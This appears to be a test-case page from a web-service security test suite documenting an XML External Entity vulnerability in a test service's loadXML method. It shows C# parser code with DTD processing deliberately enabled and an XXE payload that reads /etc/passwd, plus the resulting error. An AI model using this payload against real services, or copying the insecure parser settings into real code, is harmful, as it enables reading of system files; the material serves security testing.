# External Entity Attacks Test

**Vulnerability Type**	Dynamic

**Test Web Service URI**	http://www.wstest.com/XXE.asmx?WSDL

**Vulnerable Code Block**	
This method processes dtd/xsd and does not validate the input xml string:

    XmlReaderSettings settings = new XmlReaderSettings();
    settings.DtdProcessing = DtdProcessing.Parse;
    settings.ValidationType = ValidationType.None;
    XmlReader reader = XmlReader.Create(new StringReader(xml), settings);
    while (reader.Read()) { }

    return string.Empty;

**Attack Payload**	

    <?xml version="1.0"?>
        <!DOCTYPE foo [  
            <!ELEMENT foo ANY >
            <!ENTITY xxe SYSTEM "file:///etc/passwd" >]><foo>&xxe;</foo>

**Vulnerable Method Name**	loadXML
**Vulnerable Parameter Name**	xml
**Response**	

    System.IO.DirectoryNotFoundException: Could not find a part of the path 'c:\etc\passwd'.

**Indications of Vulnerability**	

    Web server returned: Http status code is 500 (i.e. Internal Error).
    Web service tries to load local file sent by attack payload.
